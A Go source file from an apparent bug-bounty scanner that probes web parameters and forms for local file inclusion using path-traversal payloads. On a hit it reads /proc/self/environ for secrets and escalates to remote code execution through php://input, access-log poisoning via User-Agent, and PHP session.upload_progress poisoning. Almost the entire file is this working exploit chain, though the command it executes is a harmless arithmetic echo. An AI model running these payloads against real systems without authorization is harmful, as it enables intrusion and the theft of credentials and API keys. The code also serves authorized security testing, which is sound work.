// Package lfirce detects Local File Inclusion by actually reading a
// known, universal file (/etc/passwd on Linux, windows/win.ini on
// Windows -- whichever traversal payload's response contains that
// file's unmistakable real content, not a guessed status code) and,
// where that succeeds, attempts to escalate straight to genuine remote
// code execution via PHP's php://input wrapper: a POST body containing
// a small PHP snippet that shell_exec()s a distinctively-marked echo
// command, requested through the SAME parameter with its value set to
// "php://input". If the marker comes back in the response, that's real
// OS command execution proven end-to-end, not just a file-read.
//
// php://input is used specifically because, unlike data:// or a
// remote http:// URL, it does not require PHP's allow_url_include
// setting (off by default on modern PHP) -- it is treated as a local
// stream, so it is by far the most broadly applicable LFI-to-RCE
// technique available without any assumption about the target's PHP
// configuration.
//
// Deliberately NOT attempted: log poisoning (injecting PHP into a web
// server access/error log via a crafted User-Agent, then including
// that log) and PHP session-file poisoning. Both can genuinely
// escalate LFI to RCE, but both depend on guessing a log/session file
// path that varies by distro, web server, and PHP session handler
// configuration -- getting it wrong means noisy, useless requests, and
// getting it "right" by brute-forcing paths would mean a much larger,
// noisier probe than this project's other checks make. php://input
// needs no such guess and is tried first for exactly that reason.
package lfirce

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"io"
	"math/big"
	"mime/multipart"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"time"

	"bbtool/internal/htmlform"
	"bbtool/internal/httpcheck"
	"bbtool/internal/httpproxy"
	"bbtool/internal/ratelimit"
	"bbtool/internal/rawreq"
)

const (
	SeverityCritical = "critical"
	SeverityHigh     = "high"

	maxExistingParams = 6
	maxGuessedParams  = 6
)

// Finding is one observation from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
	// LeakedContent is set only when a confirmed Linux LFI (see
	// tryReadProcSelfEnviron) went one step further and successfully
	// read /proc/self/environ -- the caller (scan.go) runs this through
	// the exact same secretscan/correlate pipeline every other leaked-
	// secret source already does (environment variables are a very
	// common real place to find a database password or API key). Empty
	// for every other finding this package produces, including a
	// confirmed Windows LFI (no equivalent universal, absolute,
	// secret-bearing Windows path exists the way /proc/self/environ
	// does on Linux).
	LeakedContent string
}

// commonLFIParamNames are tried even when NOT already present on
// pageURL -- a real LFI parameter is frequently undocumented/hidden
// from a normal crawl (an include/template-selection param a
// developer never linked anywhere).
var commonLFIParamNames = []string{"page", "file", "template", "view", "include", "doc", "path", "lang"}

// windowsIniFontsRe and windowsIniHeaderRe are checked TOGETHER (see
// looksLikeWinIni below), not as alternatives -- a real win.ini always
// has both the "[fonts]" section header and the "for 16-bit app
// support" comment line, but either ONE alone is weak: a markdown-style
// reference link or a documentation heading literally reading
// "[Fonts]" could false-match on that one alone.
var windowsIniFontsRe = regexp.MustCompile(`(?i)\[fonts\]`)
var windowsIniHeaderRe = regexp.MustCompile(`(?i)for 16-bit app support`)

func looksLikeWinIni(body string) bool {
	return windowsIniFontsRe.MatchString(body) && windowsIniHeaderRe.MatchString(body)
}

type traversalPayload struct {
	name    string
	value   string
	matches func(body string) bool
}

var traversalPayloads = []traversalPayload{
	{"Linux /etc/passwd", "../../../../../../../../etc/passwd", func(b string) bool { return httpcheck.LooksLikeLinuxPasswdFile(b) }},
	{"Windows windows/win.ini", `..\..\..\..\..\..\..\..\windows\win.ini`, func(b string) bool { return looksLikeWinIni(b) }},
}

// arithmeticMarker builds a shell-arithmetic expression to inject
// ("$((a*b))") and the decimal string of its product. shell_exec()
// (below) spawns a real /bin/sh -c, so shell arithmetic expansion
// actually evaluates -- the resulting product only ever appears in the
// response from REAL command execution, unlike a static random
// string, which a non-vulnerable app could still reflect back verbatim
// (raw, HTML-escaped, alphanumeric-stripped, ...) with no shell_exec
// ever having run. See cmdinjection's markerecho.go (the sibling
// package this technique was ported from after a live false positive)
// for the full reasoning.
func arithmeticMarker() (expr, expected string) {
	pick := func() int {
		n, err := rand.Int(rand.Reader, big.NewInt(9000))
		if err != nil {
			return 1234
		}
		return 1000 + int(n.Int64())
	}
	a, b := pick(), pick()
	return fmt.Sprintf("$((%d*%d))", a, b), strconv.Itoa(a * b)
}

func newClient(ctx context.Context) *http.Client {
	transport := &http.Transport{}
	httpproxy.Apply(ctx, transport)
	return &http.Client{
		Timeout:   15 * time.Second,
		Transport: ratelimit.WrapTransport(ctx, transport),
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			if len(via) >= 5 {
				return http.ErrUseLastResponse
			}
			return nil
		},
	}
}

func fetch(ctx context.Context, client *http.Client, method, targetURL string, body io.Reader) (status int, respBody string, rawReq string, err error) {
	req, err := http.NewRequestWithContext(ctx, method, targetURL, body)
	if err != nil {
		return 0, "", "", err
	}
	resp, err := client.Do(req)
	if err != nil {
		return 0, "", "", err
	}
	defer resp.Body.Close()
	raw, err := io.ReadAll(io.LimitReader(resp.Body, 256*1024))
	if err != nil {
		return 0, "", "", err
	}
	return resp.StatusCode, string(raw), rawreq.Capture(req), nil
}

// Test tries every existing query-string parameter on pageURL, plus
// a curated list of common-but-possibly-hidden LFI parameter names,
// for local file inclusion; any confirmed hit is immediately followed
// by one php://input RCE-escalation attempt on that same parameter.
//
// client is the caller's own HTTP client -- for an authenticated page
// this MUST be the host's authenticated session client, not a fresh
// anonymous one (same bug shape as blindsqli.Test/reflectedxss.Test's
// own 2026-09-24 fix): a page gated behind login otherwise always
// responds with the same login-redirect regardless of the injected
// path, masking any real LFI behavior on the actual authenticated
// page.
// aggressive gates the opt-in log-poisoning / PHP session.upload_progress
// LFI->RCE escalation (the caller passes scope.EnableAggressiveExploit).
// With aggressive=false behavior is identical to before: only the always-
// safe php://input escalation is attempted, and a POST-form-field LFI
// stays at confirmed file-read (High). See aggressiveLogSessionRCE's doc
// comment for why these techniques are opt-in.
func Test(ctx context.Context, client *http.Client, pageURL string, aggressive bool, onAttempt func(string)) []Finding {
	u, err := url.Parse(pageURL)
	if err != nil {
		return nil
	}
	vals := u.Query()

	names := make([]string, 0, len(vals))
	for name := range vals {
		names = append(names, name)
	}
	if len(names) > maxExistingParams {
		names = names[:maxExistingParams]
	}

	guessed := 0
	for _, name := range commonLFIParamNames {
		if guessed >= maxGuessedParams {
			break
		}
		if _, exists := vals[name]; exists {
			continue
		}
		names = append(names, name)
		guessed++
	}

	var out []Finding
	for _, name := range names {
		if ctx.Err() != nil {
			break
		}
		if f := testParam(ctx, client, u, vals, name, aggressive, onAttempt); f != nil {
			out = append(out, *f)
		}
	}
	return out
}

// TestForm mirrors Test's own "existing + guessed" strategy for a
// discovered HTML form -- found live (2026-09-28): this package had NO
// form-field testing path at all, only ever testing pageURL's own
// query string. A document-viewer/template-selector field submitted
// only via a real <form> (never appearing in any URL's own query
// string at all) was structurally invisible, even though the exact
// same include()-style vulnerability is just as reachable there.
//
// A GET-method form's fields end up in the request's own query string
// exactly like a bookmarked/linked URL parameter would, so that case is
// delegated straight to testParam (identical mechanism, including the
// php://input RCE-escalation follow-up -- a GET-delivered vulnerable
// parameter leaves the POST body entirely free for that escalation
// attempt's own raw PHP payload). A POST-method form's fields, in
// contrast, occupy the SAME raw request body php://input itself would
// need to read verbatim -- there is no way to deliver both "this field
// is now php://input" AND a raw PHP payload as the one request's own
// body, so RCE escalation is never attempted there; a confirmed
// file-read is still reported at SeverityHigh, exactly like testParam's
// own "escalation did not succeed" case already does for the
// query-string path.
func TestForm(ctx context.Context, client *http.Client, pageURL string, form htmlform.Form, aggressive bool, onAttempt func(string)) []Finding {
	actionURL, err := form.ResolveAction(pageURL)
	if err != nil {
		actionURL = pageURL
	}
	method := strings.ToUpper(strings.TrimSpace(form.Method))
	if method == "" {
		method = http.MethodPost
	}

	var testableFields []string
	baseline := map[string]string{}
	seen := map[string]bool{}
	for _, in := range form.Inputs {
		if in.Type == "submit" || in.Type == "button" || in.Type == "file" {
			continue
		}
		// Never target or invent a value for a credential field (see
		// htmlform.Input.IsCredentialField) -- a page reached during the
		// authenticated crawl is routinely the logged-in account's own
		// edit-profile form, and overwriting its password/email/username
		// would silently change the scan's own login credentials
		// mid-scan. Whatever it already held (possibly empty) is
		// submitted unchanged.
		if in.IsCredentialField() {
			baseline[in.Name] = in.Value
			continue
		}
		baseline[in.Name] = in.SyntheticValue()
		if in.Type != "hidden" && in.Name != "" && !seen[in.Name] {
			seen[in.Name] = true
			testableFields = append(testableFields, in.Name)
		}
	}
	// See htmlform.Form.SubmitFieldValue's own doc comment: a form gated
	// behind a named submit button never runs its handler at all
	// without this.
	if name, value, ok := form.SubmitFieldValue(); ok {
		baseline[name] = value
	}
	if len(testableFields) > maxExistingParams {
		testableFields = testableFields[:maxExistingParams]
	}

	guessed := 0
	for _, name := range commonLFIParamNames {
		if guessed >= maxGuessedParams {
			break
		}
		if seen[name] {
			continue
		}
		seen[name] = true
		testableFields = append(testableFields, name)
		guessed++
	}

	if method == http.MethodGet {
		u, err := url.Parse(actionURL)
		if err != nil {
			return nil
		}
		vals := url.Values{}
		for k, v := range baseline {
			vals.Set(k, v)
		}
		var out []Finding
		for _, name := range testableFields {
			if ctx.Err() != nil {
				break
			}
			if f := testParam(ctx, client, u, vals, name, aggressive, onAttempt); f != nil {
				out = append(out, *f)
			}
		}
		return out
	}

	var out []Finding
	for _, name := range testableFields {
		if ctx.Err() != nil {
			break
		}
		if f := testFormFieldParam(ctx, client, actionURL, method, baseline, name, aggressive, onAttempt); f != nil {
			out = append(out, *f)
		}
	}
	return out
}

// testFormFieldParam is testParam's POST-form-field sibling. php://input
// RCE escalation is structurally impossible here (see TestForm's own doc
// comment: the field occupies the same POST body php://input would need
// to read verbatim). Under aggressive mode only, it instead attempts
// log-poisoning / PHP session.upload_progress escalation -- techniques
// that deliver their PHP payload through a SEPARATE request (a poisoning
// request), leaving this request's body free to carry only the include
// path, so there's no body conflict. With aggressive=false it reports the
// confirmed file-read (High) exactly as before.
func testFormFieldParam(ctx context.Context, client *http.Client, actionURL, method string, baseline map[string]string, name string, aggressive bool, onAttempt func(string)) *Finding {
	for _, tp := range traversalPayloads {
		if ctx.Err() != nil {
			return nil
		}
		vals := url.Values{}
		for k, v := range baseline {
			vals.Set(k, v)
		}
		vals.Set(name, tp.value)

		if onAttempt != nil {
			onAttempt(fmt.Sprintf("trying LFI payload (%s) in form field %s at %s", tp.name, name, actionURL))
		}
		req, err := http.NewRequestWithContext(ctx, method, actionURL, strings.NewReader(vals.Encode()))
		if err != nil {
			continue
		}
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		rawReq := rawreq.Capture(req)
		resp, err := client.Do(req)
		if err != nil {
			continue
		}
		raw, err := io.ReadAll(io.LimitReader(resp.Body, 256*1024))
		resp.Body.Close()
		if err != nil {
			continue
		}
		body := string(raw)
		if !tp.matches(body) {
			continue
		}

		// Aggressive-only escalation: the field can't carry a php://input
		// PHP body, so poison a separate sink (web-server access log via
		// User-Agent, or a PHP session file) and include it through this
		// same field. Confirmed only on the unique computed-product echo.
		if aggressive {
			include := func(includePath string) (string, string, string, error) {
				iVals := url.Values{}
				for k, v := range baseline {
					iVals.Set(k, v)
				}
				iVals.Set(name, includePath)
				ireq, ierr := http.NewRequestWithContext(ctx, method, actionURL, strings.NewReader(iVals.Encode()))
				if ierr != nil {
					return "", "", "", ierr
				}
				ireq.Header.Set("Content-Type", "application/x-www-form-urlencoded")
				iraw := rawreq.Capture(ireq)
				iresp, ierr := client.Do(ireq)
				if ierr != nil {
					return "", "", "", ierr
				}
				ibody, ierr := io.ReadAll(io.LimitReader(iresp.Body, 256*1024))
				iresp.Body.Close()
				if ierr != nil {
					return "", "", "", ierr
				}
				return string(ibody), iraw, actionURL, nil
			}
			if r := aggressiveLogSessionRCE(ctx, client, actionURL, tp.value, body, include, onAttempt); r != nil {
				return buildLogSessionRCEFinding(name, "form field", r)
			}
		}

		return &Finding{
			Title:    "Local File Inclusion confirmed in form field " + name,
			Severity: SeverityHigh, Exploited: true,
			Description: fmt.Sprintf("Submitting form field %q (method %s) to %s with a %s traversal payload (%s) "+
				"returned that file's real, unmistakable content -- confirmed arbitrary local file read. RCE escalation "+
				"via php://input was not attempted: this parameter is delivered in the POST body, the same raw body "+
				"php://input itself would need to read verbatim, so there's no way to deliver both in one request -- "+
				"manual follow-up (log poisoning, session poisoning, or a different escalation path) is recommended to "+
				"escalate this confirmed file-read further.",
				name, method, actionURL, tp.name, tp.value),
			Evidence: fmt.Sprintf("%s=%s -> response matched %s's known content", name, tp.value, tp.name),
			URL:      actionURL, RawRequest: rawReq,
		}
	}
	return nil
}

// rceMarkerConfirmed reports whether expected (the decimal product a
// real shell_exec() would print) shows up verbatim in rceBody. Unlike
// the old string-marker technique, this needs no reflection-stripping
// at all: payload only ever contains the two OPERANDS as separate
// digit groups, so no raw/HTML-escaped/alphanumeric-stripped copy of
// payload can ever contain the PRODUCT's own digit sequence -- only
// genuine command execution produces that.
//
// baselineBody additionally excludes a match already present in
// ordinary page content fetched earlier in this same exploit chain --
// same belt-and-braces guard cmdinjection/markerecho.go's own
// identical arithmeticConfirmed already applies (ported from there,
// which itself ported it from ssti/wafbypass.go's tryPayloadFamilies --
// see either's own doc comment), applied here too for consistency
// across every package using this random-arithmetic-marker technique.
func rceMarkerConfirmed(rceBody, expected, payload, baselineBody string) bool {
	if expected == "" || strings.Contains(payload, expected) {
		return false
	}
	if baselineBody != "" && strings.Contains(baselineBody, expected) {
		return false
	}
	return strings.Contains(rceBody, expected)
}

func testParam(ctx context.Context, client *http.Client, u *url.URL, vals url.Values, name string, aggressive bool, onAttempt func(string)) *Finding {
	for _, tp := range traversalPayloads {
		if ctx.Err() != nil {
			return nil
		}
		testVals := url.Values{}
		for k, v := range vals {
			testVals[k] = v
		}
		testVals.Set(name, tp.value)
		testURL := *u
		testURL.RawQuery = testVals.Encode()

		if onAttempt != nil {
			onAttempt(fmt.Sprintf("trying LFI payload (%s) in parameter %s at %s", tp.name, name, u.String()))
		}
		_, body, traversalRaw, err := fetch(ctx, client, http.MethodGet, testURL.String(), nil)
		if err != nil || !tp.matches(body) {
			continue
		}

		// Exploit chain, one step further: a confirmed Linux read means
		// this is a Linux target, so replay the EXACT same traversal
		// depth against /proc/self/environ too -- a universal, absolute
		// path (like /etc/passwd itself), not a guessed application-
		// specific config location (.env, wp-config.php, ...) that would
		// vary by deployment and risk noisy, mostly-wrong requests.
		// Environment variables are a very common real place to find a
		// database password or API key (the 12-factor-app convention).
		// Pure upside: attached to whichever Finding below ends up
		// returned, regardless of whether RCE escalation also succeeds.
		var leakedEnviron string
		if tp.name == "Linux /etc/passwd" {
			if onAttempt != nil {
				onAttempt("LFI confirmed via " + name + " -- also trying /proc/self/environ at the same traversal depth")
			}
			leakedEnviron = tryReadProcSelfEnviron(ctx, client, u, vals, name, tp.value)
		}

		// Confirmed LFI. Escalate to RCE via php://input, the same
		// parameter, on a fresh request.
		if onAttempt != nil {
			onAttempt("LFI confirmed via " + name + " -- attempting RCE escalation via php://input")
		}
		expr, expected := arithmeticMarker()
		rceVals := url.Values{}
		for k, v := range vals {
			rceVals[k] = v
		}
		rceVals.Set(name, "php://input")
		rceURL := *u
		rceURL.RawQuery = rceVals.Encode()
		payload := fmt.Sprintf("<?php echo shell_exec('echo %s'); ?>", expr)

		_, rceBody, rceRaw, rceErr := fetch(ctx, client, http.MethodPost, rceURL.String(), strings.NewReader(payload))
		if rceErr == nil && rceMarkerConfirmed(rceBody, expected, payload, body) {
			return &Finding{
				Title:    "Remote code execution via LFI (php://input) confirmed in parameter " + name,
				Severity: SeverityCritical, Exploited: true,
				Description: fmt.Sprintf("Local file inclusion was confirmed in parameter %q at %s via a %s traversal "+
					"payload. Escalating further: requesting the same parameter as php://input with a small PHP "+
					"payload in the POST body (running shell_exec('echo %s')) made the server run a real shell "+
					"arithmetic expression, and the response contained %q -- the exact product of the two injected "+
					"operands, a value that only appears if a real shell actually evaluated it -- the server executed "+
					"injected PHP code, and that PHP code ran an OS command, both confirmed with real computed output, "+
					"not inferred from a status code.",
					name, u.String(), tp.name, expr, expected),
				Evidence: fmt.Sprintf("%s=php://input, body=%s -> response contained %q (computed product, not a literal marker)", name, payload, expected),
				URL:      rceURL.String(), RawRequest: rceRaw, LeakedContent: leakedEnviron,
			}
		}

		// Aggressive-only fallback: php://input didn't land (target may not
		// be PHP, or restricts the wrapper), so try log-poisoning / PHP
		// session.upload_progress escalation through this same parameter.
		if aggressive {
			include := func(includePath string) (string, string, string, error) {
				iVals := url.Values{}
				for k, v := range vals {
					iVals[k] = v
				}
				iVals.Set(name, includePath)
				iURL := *u
				iURL.RawQuery = iVals.Encode()
				_, ibody, iraw, ierr := fetch(ctx, client, http.MethodGet, iURL.String(), nil)
				return ibody, iraw, iURL.String(), ierr
			}
			if r := aggressiveLogSessionRCE(ctx, client, u.String(), tp.value, body, include, onAttempt); r != nil {
				f := buildLogSessionRCEFinding(name, "parameter", r)
				f.LeakedContent = leakedEnviron
				return f
			}
		}

		return &Finding{
			Title:    "Local File Inclusion confirmed in parameter " + name,
			Severity: SeverityHigh, Exploited: true, LeakedContent: leakedEnviron,
			Description: fmt.Sprintf("Requesting parameter %q at %s with a %s traversal payload (%s) returned that "+
				"file's real, unmistakable content -- confirmed arbitrary local file read. Escalation to remote code "+
				"execution via php://input was attempted and did not succeed (the target may not be PHP, may have "+
				"restricted the php://input wrapper, or may not be including the parameter's raw value directly) -- "+
				"this is still a serious, confirmed file-read vulnerability; verify manually whether a different "+
				"escalation path (log poisoning, session poisoning) applies to this specific stack.",
				name, u.String(), tp.name, tp.value),
			Evidence: fmt.Sprintf("%s=%s -> response matched %s's known content", name, tp.value, tp.name),
			URL:      testURL.String(), RawRequest: traversalRaw,
		}
	}
	return nil
}

// procSelfEnvironRe confirms /proc/self/environ's own real shape: a
// NUL byte immediately followed by an uppercase-shaped environment-
// variable assignment. A bare directory-traversal 404, or an unrelated
// page reflecting attacker input back, would essentially never happen
// to contain this exact combination.
var procSelfEnvironRe = regexp.MustCompile(`\x00[A-Z_][A-Z0-9_]*=`)

// tryReadProcSelfEnviron replays passwdPayload's exact traversal depth
// (swapping its "etc/passwd" suffix for "proc/self/environ") on a fresh
// request through the same parameter -- see its call site's own doc
// comment for why this specific file, not a guessed application config
// path. Returns "" (never logged as its own failure -- this is a pure-
// upside follow-up to an LFI that's already confirmed either way) if
// the request fails or the response doesn't genuinely look like real
// environ content.
func tryReadProcSelfEnviron(ctx context.Context, client *http.Client, u *url.URL, vals url.Values, name, passwdPayload string) string {
	environPayload := strings.Replace(passwdPayload, "etc/passwd", "proc/self/environ", 1)
	if environPayload == passwdPayload {
		return "" // paranoia: the replace didn't actually change anything
	}
	testVals := url.Values{}
	for k, v := range vals {
		testVals[k] = v
	}
	testVals.Set(name, environPayload)
	testURL := *u
	testURL.RawQuery = testVals.Encode()

	_, body, _, err := fetch(ctx, client, http.MethodGet, testURL.String(), nil)
	if err != nil || !procSelfEnvironRe.MatchString(body) {
		return ""
	}
	return body
}

// poisonableAccessLogSuffixes is a BOUNDED (never exhaustive) set of the
// standard Linux web-server access-log paths an attacker-controlled
// User-Agent header is written to verbatim (Apache's "combined" format
// and nginx's default log_format both log it). Brute-forcing every
// conceivable distro/vhost log path would be exactly the noisy, mostly-
// wrong probing this package's doc comment warns against, so this stays
// small and standard.
var poisonableAccessLogSuffixes = []string{
	"var/log/apache2/access.log",
	"var/log/apache/access.log",
	"var/log/httpd/access_log",
	"var/log/nginx/access.log",
}

// sessionSaveDirSuffixes is the matching bounded set of standard PHP
// session.save_path directories, for the session.upload_progress
// poisoning technique (attempted only after log poisoning fails).
var sessionSaveDirSuffixes = []string{
	"var/lib/php/sessions",
	"var/lib/php5/sessions",
	"tmp",
	"var/tmp",
}

// logPoisonResult carries what a confirmed aggressive LFI->RCE escalation
// proved, so the two call sites (query-param and form-field) can build a
// consistent Finding.
type logPoisonResult struct {
	technique   string // human-readable technique name for the finding
	includePath string // the poisoned sink path that got included
	phpPayload  string // the benign PHP marker snippet written into the sink
	expected    string // the computed product echoed back by the real shell
	rawReq      string // the raw include request (Repeater evidence)
	includeURL  string // URL the include request hit
}

// aggressiveLogSessionRCE is the shared opt-in (aggressive-only) LFI->RCE
// escalation used by both the query-param and POST-form-field paths. It
// writes a benign PHP marker (shell_exec('echo $((a*b))'), echoing a
// unique computed product) into a poisonable sink via a SEPARATE request
// -- a web-server access log (via the User-Agent header) first, then a
// PHP session file (via session.upload_progress) -- and then includes
// that sink through the caller-supplied include closure. It returns a
// result ONLY when the unique computed product is echoed back by a real
// shell (rceMarkerConfirmed, which also re-verifies the product was
// ABSENT from the clean LFI baseline), never on reflection or mere
// acceptance; nil (nothing fired) is the common, correct outcome, since
// both techniques are inherently distro/web-server/PHP-config dependent.
//
// Both techniques are Linux PHP techniques, so this returns nil
// immediately unless the confirmed traversal was the /etc/passwd one
// (its "etc/passwd" suffix is swapped for the log/session path at the
// SAME, already-proven traversal depth -- the exact trick
// tryReadProcSelfEnviron uses). A Windows win.ini LFI is skipped.
func aggressiveLogSessionRCE(ctx context.Context, client *http.Client, poisonURL, confirmedTraversal, baselineBody string, include func(includePath string) (body, raw, includeURL string, err error), onAttempt func(string)) *logPoisonResult {
	if !strings.Contains(confirmedTraversal, "etc/passwd") {
		return nil
	}

	expr, expected := arithmeticMarker()
	phpPayload := fmt.Sprintf("<?php echo shell_exec('echo %s'); ?>", expr)

	tryInclude := func(suffix, technique string) *logPoisonResult {
		includePath := strings.Replace(confirmedTraversal, "etc/passwd", suffix, 1)
		body, raw, includeURL, err := include(includePath)
		if err != nil {
			return nil
		}
		if !rceMarkerConfirmed(body, expected, phpPayload, baselineBody) {
			return nil
		}
		return &logPoisonResult{technique, includePath, phpPayload, expected, raw, includeURL}
	}

	// --- Web-server log poisoning (User-Agent -> access log) ---
	if onAttempt != nil {
		onAttempt("LFI confirmed -- aggressive mode: poisoning web-server access log via User-Agent, then including it")
	}
	if poisonUserAgent(ctx, client, poisonURL, phpPayload) == nil {
		for _, suffix := range poisonableAccessLogSuffixes {
			if ctx.Err() != nil {
				return nil
			}
			if r := tryInclude(suffix, "web-server access-log poisoning (User-Agent)"); r != nil {
				return r
			}
		}
	}

	// --- PHP session.upload_progress poisoning ---
	if onAttempt != nil {
		onAttempt("log poisoning did not confirm -- attempting PHP session.upload_progress poisoning")
	}
	sid := sessionID()
	if poisonSessionUploadProgress(ctx, client, poisonURL, sid, phpPayload) == nil {
		for _, dir := range sessionSaveDirSuffixes {
			if ctx.Err() != nil {
				return nil
			}
			if r := tryInclude(dir+"/sess_"+sid, "PHP session.upload_progress poisoning"); r != nil {
				return r
			}
		}
	}
	return nil
}

// poisonUserAgent sends one request to targetURL with the benign PHP
// marker as its User-Agent header, so a verbatim-logging web server
// writes that PHP into its access log. Any response is discarded.
func poisonUserAgent(ctx context.Context, client *http.Client, targetURL, phpPayload string) error {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, targetURL, nil)
	if err != nil {
		return err
	}
	req.Header.Set("User-Agent", phpPayload)
	resp, err := client.Do(req)
	if err != nil {
		return err
	}
	io.Copy(io.Discard, io.LimitReader(resp.Body, 4096))
	resp.Body.Close()
	return nil
}

// poisonSessionUploadProgress sends one multipart upload carrying a field
// named exactly PHP_SESSION_UPLOAD_PROGRESS (whose value PHP persists
// into the on-disk session file while the upload is in progress), under a
// known PHPSESSID cookie so the resulting sess_<sid> file path is
// predictable. A file part is included to actually trigger upload-
// progress tracking. Benign payload only; any response is discarded.
func poisonSessionUploadProgress(ctx context.Context, client *http.Client, targetURL, sid, phpPayload string) error {
	var buf bytes.Buffer
	mw := multipart.NewWriter(&buf)
	if err := mw.WriteField("PHP_SESSION_UPLOAD_PROGRESS", phpPayload); err != nil {
		return err
	}
	fw, err := mw.CreateFormFile("file", "x.txt")
	if err != nil {
		return err
	}
	fw.Write([]byte("x"))
	mw.Close()

	req, err := http.NewRequestWithContext(ctx, http.MethodPost, targetURL, &buf)
	if err != nil {
		return err
	}
	req.Header.Set("Content-Type", mw.FormDataContentType())
	req.AddCookie(&http.Cookie{Name: "PHPSESSID", Value: sid})
	resp, err := client.Do(req)
	if err != nil {
		return err
	}
	io.Copy(io.Discard, io.LimitReader(resp.Body, 4096))
	resp.Body.Close()
	return nil
}

// sessionID returns a random PHPSESSID-shaped value.
func sessionID() string {
	b := make([]byte, 8)
	if _, err := rand.Read(b); err != nil {
		return "bbtoolsess00000000"
	}
	return "bbtool" + hex.EncodeToString(b)
}

// buildLogSessionRCEFinding builds the Critical, confirmed-RCE finding for
// a successful aggressive log/session escalation -- pointing at the exact
// include request that returned the real computed command output.
func buildLogSessionRCEFinding(name, locationDesc string, r *logPoisonResult) *Finding {
	return &Finding{
		Title:    "Remote code execution via LFI (" + r.technique + ") confirmed in " + locationDesc + " " + name,
		Severity: SeverityCritical, Exploited: true,
		Description: fmt.Sprintf("Local file inclusion was already confirmed in %s %q. Escalating under aggressive mode: a "+
			"benign PHP marker (shell_exec('echo ...')) was written into a poisonable sink via %s, then included through "+
			"the same %s by setting it to %q. The response contained %q -- the exact product of two randomly-chosen "+
			"operands, a value that only appears if a real shell actually evaluated it -- confirming the server executed "+
			"injected PHP that in turn ran an OS command, not inferred from a status code or reflected text.",
			locationDesc, name, r.technique, locationDesc, r.includePath, r.expected),
		Evidence: fmt.Sprintf("%s=%s -> included poisoned sink (%s), response contained %q (computed product, not a literal marker)",
			name, r.includePath, r.technique, r.expected),
		URL: r.includeURL, RawRequest: r.rawReq,
	}
}
